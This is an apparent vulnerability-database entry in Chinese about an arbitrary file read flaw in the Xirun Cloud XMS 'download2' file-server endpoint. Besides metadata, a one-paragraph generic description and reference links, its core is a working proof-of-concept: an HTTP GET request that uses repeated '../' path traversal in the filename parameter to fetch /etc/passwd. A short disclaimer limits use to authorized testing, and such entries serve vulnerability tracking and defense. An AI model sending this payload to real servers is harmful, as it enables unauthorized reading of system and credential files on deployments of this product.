---
title: 西软云XMS download2 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 西软云XMS
published: '2024-12-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/96cf670b-4191-4dac-b90f-f8dd1a3e89d6
biupoc_url: https://poc.biu.life/ti/W5X98vPmon2a0NdAVQUSz_hJhqWSRoWTnLVtUCNytijavV_P2qOmz8HSRODvG6TlXklFGgg4ssRqnjTM6RDy_XybLdxzv3kch-Y
references:
- https://www.yingjikeji.cn/sys-nd/690.html
- https://www.gm7.org/archives/16345
- https://www.gm7.org/archives/16608
- https://www.ddpoc.com/DVB-2024-6309.html
- https://security.zone.ci/vulns/msec/307809.html
- https://www.cnblogs.com/Domren/articles/18801804
---

# 西软云XMS download2 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/W5X98vPmon2a0NdAVQUSz_hJhqWSRoWTnLVtUCNytijavV_P2qOmz8HSRODvG6TlXklFGgg4ssRqnjTM6RDy_XybLdxzv3kch-Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：西软云XMS
- **收录日期**：2024-12-16
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
GET /FoxhisFileServer/action?method=download2&filename=/..//..//..//..//..//..//..//..//..//..//..//../etc/passwd HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Safari/537.36
```

独立文件：[`pocs/2024/2024_西软云xms-download2-任意文件读取漏洞.http`](../../pocs/2024/2024_西软云xms-download2-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/96cf670b-4191-4dac-b90f-f8dd1a3e89d6
- https://www.yingjikeji.cn/sys-nd/690.html
- https://www.gm7.org/archives/16345
- https://www.gm7.org/archives/16608
- https://www.ddpoc.com/DVB-2024-6309.html
- https://security.zone.ci/vulns/msec/307809.html
- https://www.cnblogs.com/Domren/articles/18801804
